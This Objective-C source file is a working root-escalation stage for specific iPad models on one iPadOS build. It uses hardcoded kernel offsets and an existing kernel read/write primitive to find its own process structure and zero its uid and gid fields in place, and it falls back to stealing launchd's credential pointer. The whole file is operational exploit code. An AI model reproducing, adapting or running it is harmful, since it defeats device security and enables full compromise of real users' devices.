// iPad14,5 / iPadOS 27.0.1 (24A446) root escalation over Terminus KRW.
//
// Static addresses are pre-KASLR VAs from kernelcache.release.ipad14
// (sha256 9bb7bb12...d449e5a). Evidence for each offset is in
// work/ipad14_5_offsets_notes.md.
//
// Chain:
//   allproc -> proc (p_pid == getpid()) -> p_ro (+0x18) -> p_ucred (+0x30)
//   ucred.cr_uid/ruid/svuid (0x18/0x1c/0x20) and gids (0x28/0x68) are checked
//   against getuid()/getgid() before any qword write, then zeroed in place
//   while preserving the neighbouring fields in each qword.

#import "ipad14_5_root.h"

#import <errno.h>
#import <stdarg.h>
#import <string.h>
#import <sys/sysctl.h>
#import <unistd.h>

static const uint64_t kIPad145StaticKernelBase = 0xfffffe000700c000ULL;
static const uint64_t kIPad145AllProc = 0xfffffe000b6bc540ULL;
static const uint64_t kIPad145SecondProcList = 0xfffffe000b6bc548ULL;
static const uint64_t kIPad145KernProcPtr = 0xfffffe0007e9b0b8ULL;
static const uint64_t kIPad145PidHashDescriptor = 0xfffffe000b6fb1f8ULL;

static const uint64_t kProcListNext = 0x0;
static const uint64_t kProcRo = 0x18;
static const uint64_t kProcPid = 0x60;
static const uint64_t kProcRoUcred = 0x30;

static const uint64_t kUcredUid = 0x18;   // uid (low32) | ruid (high32)
static const uint64_t kUcredSvuid = 0x20; // svuid (low32) | ngroups (high32)
static const uint64_t kUcredGid = 0x28;   // cr_groups[0] = gid
static const uint64_t kUcredRgid = 0x68;  // rgid (low32) | svgid (high32)

static BOOL SysctlEquals(const char *name, const char *expected)
{
    char value[64] = {0};
    size_t size = sizeof(value);
    if (sysctlbyname(name, value, &size, NULL, 0) != 0 || size == 0) {
        return NO;
    }
    value[sizeof(value) - 1] = '\0';
    return strcmp(value, expected) == 0;
}

BOOL KRWIPad14RootProfileMatches(void)
{
    return (SysctlEquals("hw.machine", "iPad14,5") ||
            SysctlEquals("hw.machine", "iPad14,6")) &&
           SysctlEquals("kern.osversion", "24A446");
}

static BOOL IsKernelPointer(uint64_t value)
{
    if (value == 0) return NO;
    uint64_t normalized = value | 0x0f00000000000000ULL;
    return (normalized & 0xffff800000000000ULL) == 0xffff800000000000ULL;
}

static void Emit(krw_log_block_t logger, NSString *format, ...)
{
    if (!logger) return;
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    logger(line);
}

static BOOL Read64(uint64_t address, uint64_t *out, krw_log_block_t logger,
                   NSString *label)
{
    uint64_t value = 0;
    int status = krw_kreadbuf(address, &value, sizeof(value));
    if (status != KRWStatusOK) {
        Emit(logger, @"ROOT FAIL read %@ @%#llx: %@", label,
             (unsigned long long)address, krw_last_error() ?: @"?");
        return NO;
    }
    *out = value;
    Emit(logger, @"ROOT read %@ @%#llx = %#llx", label,
         (unsigned long long)address, (unsigned long long)value);
    return YES;
}

static BOOL Read32(uint64_t address, uint32_t *out, krw_log_block_t logger,
                   NSString *label)
{
    uint32_t value = 0;
    int status = krw_kreadbuf(address, &value, sizeof(value));
    if (status != KRWStatusOK) {
        Emit(logger, @"ROOT FAIL read %@ @%#llx: %@", label,
             (unsigned long long)address, krw_last_error() ?: @"?");
        return NO;
    }
    *out = value;
    Emit(logger, @"ROOT read %@ @%#llx = %#x", label,
         (unsigned long long)address, value);
    return YES;
}

static BOOL Write64(uint64_t address, uint64_t value, krw_log_block_t logger,
                    NSString *label)
{
    int status = krw_kwrite64_exact(address, value);
    if (status != KRWStatusOK) {
        Emit(logger, @"ROOT FAIL write %@ @%#llx: %@", label,
             (unsigned long long)address, krw_last_error() ?: @"?");
        return NO;
    }
    uint64_t readback = 0;
    int readStatus = krw_kreadbuf(address, &readback, sizeof(readback));
    if (readStatus != KRWStatusOK || readback != value) {
        Emit(logger, @"ROOT FAIL verify %@ @%#llx: back=%#llx want=%#llx %@",
             label, (unsigned long long)address, (unsigned long long)readback,
             (unsigned long long)value, krw_last_error() ?: @"?");
        return NO;
    }
    Emit(logger, @"ROOT wrote %@ @%#llx = %#llx (verified)", label,
         (unsigned long long)address, (unsigned long long)value);
    return YES;
}

// Logs offsets in [base, base + 0x100) holding the 32-bit value wanted. Used
// to diagnose a layout mismatch without writing anything.
static void ScanCredential(uint64_t ucred, uint32_t wanted, krw_log_block_t logger)
{
    uint8_t buffer[0x100] = {0};
    if (krw_kreadbuf(ucred, buffer, sizeof(buffer)) != KRWStatusOK) {
        Emit(logger, @"ROOT scan cred @%#llx failed: %@",
             (unsigned long long)ucred, krw_last_error() ?: @"?");
        return;
    }
    NSMutableString *hits = [NSMutableString string];
    for (size_t off = 0; off + 4 <= sizeof(buffer); off += 4) {
        uint32_t value = 0;
        memcpy(&value, buffer + off, sizeof(value));
        if (value == wanted) {
            [hits appendFormat:@"%s0x%zu", hits.length ? "," : "", off];
        }
    }
    Emit(logger, @"ROOT scan cred %#x @%#llx: %@",
         wanted, (unsigned long long)ucred, hits.length ? hits : @"(none)");
}

static BOOL FindProcInList(uint64_t list_head, NSString *list_name, pid_t wanted,
                           uint64_t *out, int *entries_out, krw_log_block_t logger)
{
    uint64_t proc = 0;
    if (krw_kreadbuf(list_head, &proc, sizeof(proc)) != KRWStatusOK) {
        Emit(logger, @"ROOT %@ head @%#llx read failed: %@", list_name,
             (unsigned long long)list_head, krw_last_error() ?: @"?");
        return NO;
    }
    Emit(logger, @"ROOT %@ head @%#llx = %#llx", list_name,
         (unsigned long long)list_head, (unsigned long long)proc);
    int count = 0;
    for (int depth = 0; depth < 4096 && proc != 0; depth++) {
        if (!IsKernelPointer(proc)) {
            Emit(logger, @"ROOT %@ walk stopped at depth %d: %#llx is not a kernel pointer",
                 list_name, depth, (unsigned long long)proc);
            break;
        }
        uint64_t pidword = 0, next = 0, ro = 0, owner = 0;
        if (krw_kreadbuf(proc + kProcPid, &pidword, sizeof(pidword)) != KRWStatusOK) {
            Emit(logger, @"ROOT %@ pid read failed at %#llx: %@", list_name,
                 (unsigned long long)(proc + kProcPid), krw_last_error() ?: @"?");
            break;
        }
        if (krw_kreadbuf(proc + kProcListNext, &next, sizeof(next)) != KRWStatusOK) {
            Emit(logger, @"ROOT %@ next read failed at %#llx: %@", list_name,
                 (unsigned long long)proc, krw_last_error() ?: @"?");
            break;
        }
        if (krw_kreadbuf(proc + kProcRo, &ro, sizeof(ro)) != KRWStatusOK) {
            ro = 0;
        }
        if (IsKernelPointer(ro) &&
            krw_kreadbuf(ro, &owner, sizeof(owner)) != KRWStatusOK) {
            owner = 0;
        }
        uint32_t pid = (uint32_t)pidword;
        count++;
        if (depth < 12) {
            Emit(logger, @"ROOT %@[%d] proc=%#llx next=%#llx pid=%u word+4=%#x ro=%#llx owner=%#llx",
                 list_name, depth, (unsigned long long)proc,
                 (unsigned long long)next, pid, (unsigned)(pidword >> 32),
                 (unsigned long long)ro, (unsigned long long)owner);
        }
        if (pid == (uint32_t)wanted) {
            Emit(logger, @"ROOT found pid %d at proc %#llx in %@ (depth %d)",
                 wanted, (unsigned long long)proc, list_name, depth);
            if (out) *out = proc;
            if (entries_out) *entries_out = count;
            return YES;
        }
        proc = next;
    }
    if (entries_out) *entries_out = count;
    Emit(logger, @"ROOT %@ walk ended: entries=%d", list_name, count);
    return NO;
}

// proc_find's hash: pid ^= pid >> 16; *0x7feb352d; ^= >>15; *0x846ca68b; ^= >>16.
static uint32_t ProcPIDHash(uint32_t pid)
{
    uint32_t x = pid ^ (pid >> 16);
    x *= 0x7feb352dU;
    x ^= x >> 15;
    x *= 0x846ca68bU;
    return x ^ (x >> 16);
}

// Mirrors proc_find's bucket walk:
//   desc = *pid_hash_descriptor;
//   shift = (desc >> 48) & 0x3f; table = desc | 0xff000000000000;
//   bucket = hash & (-1ULL >> shift); entry = table[bucket];
//   link points at proc + 0xa0; pid is at link - 0x40; next is *link.
static BOOL FindProcByHash(uint64_t slide, pid_t wanted, uint64_t *out,
                           krw_log_block_t logger)
{
    uint64_t descAddr = kIPad145PidHashDescriptor + slide;
    uint64_t desc = 0;
    if (!Read64(descAddr, &desc, logger, @"pid_hash_descriptor")) {
        return NO;
    }
    uint32_t shift = (uint32_t)((desc >> 48) & 0x3f);
    uint64_t table = desc | 0xff000000000000ULL;
    uint64_t mask = 0xffffffffffffffffULL >> shift;
    uint32_t hash = ProcPIDHash((uint32_t)wanted);
    uint32_t bucket = hash & (uint32_t)mask;
    uint64_t slotAddr = table + ((uint64_t)bucket << 3);
    Emit(logger, @"ROOT hash desc=%#llx shift=%u table=%#llx mask=%#llx pid=%d hash=%#x bucket=%u slot=%#llx",
         (unsigned long long)desc, shift, (unsigned long long)table,
         (unsigned long long)mask, wanted, hash, bucket,
         (unsigned long long)slotAddr);

    uint64_t link = 0;
    if (krw_kreadbuf(slotAddr, &link, sizeof(link)) != KRWStatusOK) {
        Emit(logger, @"ROOT hash slot read failed @%#llx: %@",
             (unsigned long long)slotAddr, krw_last_error() ?: @"?");
        return NO;
    }
    for (int hop = 0; hop < 128 && link != 0; hop++) {
        if (!IsKernelPointer(link)) {
            Emit(logger, @"ROOT hash chain stopped at hop %d: link=%#llx not kernel",
                 hop, (unsigned long long)link);
            return NO;
        }
        uint32_t pid = 0;
        if (krw_kreadbuf(link - 0x40, &pid, sizeof(pid)) != KRWStatusOK) {
            Emit(logger, @"ROOT hash pid read failed at link-0x40=%#llx: %@",
                 (unsigned long long)(link - 0x40), krw_last_error() ?: @"?");
            return NO;
        }
        if (pid == (uint32_t)wanted) {
            uint64_t proc = link - 0xa0;
            Emit(logger, @"ROOT found pid %d at proc %#llx via pid hash (bucket %u, hop %d)",
                 wanted, (unsigned long long)proc, bucket, hop);
            if (out) *out = proc;
            return YES;
        }
        uint64_t next = 0;
        if (krw_kreadbuf(link, &next, sizeof(next)) != KRWStatusOK) {
            Emit(logger, @"ROOT hash next read failed at link=%#llx: %@",
                 (unsigned long long)link, krw_last_error() ?: @"?");
            return NO;
        }
        link = next;
    }
    Emit(logger, @"ROOT pid %d not found in pid hash bucket %u (slot=%#llx)",
         wanted, bucket, (unsigned long long)slotAddr);
    return NO;
}

static BOOL FindProc(uint64_t slide, pid_t wanted, uint64_t *out,
                     krw_log_block_t logger)
{
    int entries = 0;
    if (FindProcInList(kIPad145AllProc + slide, @"allproc", wanted, out,
                       &entries, logger)) {
        return YES;
    }
    if (FindProcInList(kIPad145SecondProcList + slide, @"procList+8", wanted, out,
                       &entries, logger)) {
        return YES;
    }
    uint64_t kernproc = 0;
    if (krw_kreadbuf(kIPad145KernProcPtr + slide, &kernproc, sizeof(kernproc)) == KRWStatusOK) {
        uint64_t pidword = 0;
        uint32_t kernpid = 0;
        if (IsKernelPointer(kernproc) &&
            krw_kreadbuf(kernproc + kProcPid, &pidword, sizeof(pidword)) == KRWStatusOK) {
            kernpid = (uint32_t)pidword;
        }
        Emit(logger, @"ROOT kernproc global @%#llx = %#llx (pid=%u)",
             (unsigned long long)(kIPad145KernProcPtr + slide),
             (unsigned long long)kernproc, kernpid);
    }
    if (FindProcByHash(slide, wanted, out, logger)) {
        return YES;
    }
    Emit(logger, @"ROOT pid %d not found in any proc list or pid hash", wanted);
    return NO;
}

int KRWIPad145EscalateToRoot(krw_log_block_t logger)
{
    if (!KRWIPad14RootProfileMatches()) {
        Emit(logger, @"ROOT skipped: profile is not iPad14,5/14,6 on 24A446");
        return KRWStatusInvalidArgument;
    }
    if (!krw_is_ready()) {
        Emit(logger, @"ROOT skipped: KRW is not ready");
        return KRWStatusNotReady;
    }

    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;
    if (info.kernelBase != kIPad145StaticKernelBase + slide) {
        Emit(logger, @"ROOT FAIL base mismatch: info=%#llx expected=%#llx (slide %#llx)",
             (unsigned long long)info.kernelBase,
             (unsigned long long)(kIPad145StaticKernelBase + slide),
             (unsigned long long)slide);
        return KRWStatusVerificationFailed;
    }
    Emit(logger, @"ROOT session base=%#llx slide=%#llx caps=%#llx",
         (unsigned long long)info.kernelBase,
         (unsigned long long)info.kernelSlide,
         (unsigned long long)info.capabilities);

    uid_t realUid = getuid();
    gid_t realGid = getgid();
    Emit(logger, @"ROOT before: uid=%u euid=%u gid=%u egid=%u",
         (unsigned)realUid, (unsigned)geteuid(), (unsigned)realGid,
         (unsigned)getegid());

    uint64_t allproc = kIPad145AllProc + slide;
    (void)allproc;
    uint64_t selfProc = 0;
    if (!FindProc(slide, getpid(), &selfProc, logger)) {
        return KRWStatusVerificationFailed;
    }

    uint64_t selfRo = 0, selfCred = 0;
    if (!Read64(selfProc + kProcRo, &selfRo, logger, @"self.p_ro") ||
        !IsKernelPointer(selfRo) ||
        !Read64(selfRo + kProcRoUcred, &selfCred, logger, @"self.p_ucred") ||
        !IsKernelPointer(selfCred)) {
        Emit(logger, @"ROOT FAIL: self proc/ro/ucred chain invalid");
        return KRWStatusVerificationFailed;
    }
    uint64_t selfRoOwner = 0;
    if (Read64(selfRo, &selfRoOwner, logger, @"self.p_ro.owner") &&
        selfRoOwner != selfProc) {
        Emit(logger, @"ROOT note: p_ro.owner=%#llx != selfProc=%#llx (offset mismatch or shared ro)",
             (unsigned long long)selfRoOwner, (unsigned long long)selfProc);
    }

    // Validate the credential layout against the live uid before writing.
    uint32_t uidAt18 = 0, uidAt1c = 0, uidAt20 = 0, ngroups = 0;
    BOOL uidLayout = Read32(selfCred + kUcredUid, &uidAt18, logger, @"cred.uid") &&
                     Read32(selfCred + kUcredUid + 4, &uidAt1c, logger, @"cred.ruid") &&
                     Read32(selfCred + kUcredSvuid, &uidAt20, logger, @"cred.svuid") &&
                     Read32(selfCred + kUcredSvuid + 4, &ngroups, logger, @"cred.ngroups");
    uidLayout = uidLayout && uidAt18 == (uint32_t)realUid &&
                uidAt1c == (uint32_t)realUid && uidAt20 == (uint32_t)realUid;
    Emit(logger, @"ROOT uid layout check: %@ (uid=%u ruid=%u svuid=%u ngroups=%u)",
         uidLayout ? @"MATCH" : @"MISMATCH", uidAt18, uidAt1c, uidAt20, ngroups);
    if (!uidLayout) {
        ScanCredential(selfCred, (uint32_t)realUid, logger);
    }

    BOOL wroteAny = NO;
    if (uidLayout) {
        // qword @0x18: uid | ruid<<32 -> zero both.
        uint64_t q = 0;
        if (Read64(selfCred + kUcredUid, &q, logger, @"cred.q18") &&
            (uint32_t)q == (uint32_t)realUid && (uint32_t)(q >> 32) == (uint32_t)realUid) {
            wroteAny |= Write64(selfCred + kUcredUid, 0, logger, @"cred.q18.zero");
        }
        // qword @0x20: svuid | (ngroups<<32) -> zero svuid, keep upper word.
        if (Read64(selfCred + kUcredSvuid, &q, logger, @"cred.q20") &&
            (uint32_t)q == (uint32_t)realUid) {
            wroteAny |= Write64(selfCred + kUcredSvuid, q & 0xffffffff00000000ULL,
                                logger, @"cred.q20.svuid=0");
        }
    }

    // Group ids follow the same layout on 27.x; check cr_groups[0] == getgid().
    uint32_t gidAt28 = 0, gidAt6c = 0;
    BOOL gidLayout = Read32(selfCred + kUcredGid, &gidAt28, logger, @"cred.gid") &&
                     Read32(selfCred + kUcredRgid + 4, &gidAt6c, logger, @"cred.svgid") &&
                     gidAt28 == (uint32_t)realGid && gidAt6c == (uint32_t)realGid;
    Emit(logger, @"ROOT gid layout check: %@ (gid=%u svgid=%u)",
         gidLayout ? @"MATCH" : @"MISMATCH", gidAt28, gidAt6c);
    if (gidLayout) {
        uint64_t q = 0;
        if (Read64(selfCred + kUcredGid, &q, logger, @"cred.q28") &&
            (uint32_t)q == (uint32_t)realGid) {
            wroteAny |= Write64(selfCred + kUcredGid, q & 0xffffffff00000000ULL,
                                logger, @"cred.q28.gid=0");
        }
        if (Read64(selfCred + kUcredRgid, &q, logger, @"cred.q68") &&
            (uint32_t)q == (uint32_t)realGid && (uint32_t)(q >> 32) == (uint32_t)realGid) {
            wroteAny |= Write64(selfCred + kUcredRgid, 0, logger, @"cred.q68.rgid/svgid=0");
        }
    }

    Emit(logger, @"ROOT after in-place patch: uid=%u euid=%u gid=%u egid=%u",
         (unsigned)getuid(), (unsigned)geteuid(), (unsigned)getgid(),
         (unsigned)getegid());

    if (geteuid() == 0 && getuid() == 0) {
        Emit(logger, @"KRW_API ROOT PASS uid=0 euid=0 gid=%u egid=%u (in-place ucred)",
             (unsigned)getgid(), (unsigned)getegid());
        return KRWStatusOK;
    }

    // Fallback: borrow launchd's (pid 1) credential pointer.
    Emit(logger, @"ROOT in-place patch did not yield uid 0; trying launchd cred borrow");
    uint64_t launchdProc = 0;
    if (!FindProc(slide, 1, &launchdProc, logger)) {
        return KRWStatusVerificationFailed;
    }
    uint64_t launchdRo = 0, launchdCred = 0;
    if (!Read64(launchdProc + kProcRo, &launchdRo, logger, @"launchd.p_ro") ||
        !IsKernelPointer(launchdRo) ||
        !Read64(launchdRo + kProcRoUcred, &launchdCred, logger, @"launchd.p_ucred") ||
        !IsKernelPointer(launchdCred)) {
        Emit(logger, @"ROOT FAIL: launchd proc/ro/ucred chain invalid");
        return KRWStatusVerificationFailed;
    }
    uint32_t launchdUid = 0;
    (void)Read32(launchdCred + kUcredUid, &launchdUid, logger, @"launchd.cr_uid");
    if (launchdUid != 0) {
        Emit(logger, @"ROOT FAIL: launchd cred uid is %u, expected 0", launchdUid);
        return KRWStatusVerificationFailed;
    }
    if (!Write64(selfRo + kProcRoUcred, launchdCred, logger, @"self.p_ro.p_ucred")) {
        return KRWStatusVerificationFailed;
    }
    Emit(logger, @"ROOT after launchd borrow: uid=%u euid=%u gid=%u egid=%u",
         (unsigned)getuid(), (unsigned)geteuid(), (unsigned)getgid(),
         (unsigned)getegid());
    if (geteuid() == 0 && getuid() == 0) {
        Emit(logger, @"KRW_API ROOT PASS uid=0 euid=0 (launchd ucred borrow)");
        return KRWStatusOK;
    }
    Emit(logger, @"ROOT FAIL: euid is still %u", (unsigned)geteuid());
    (void)wroteAny;
    return KRWStatusVerificationFailed;
}
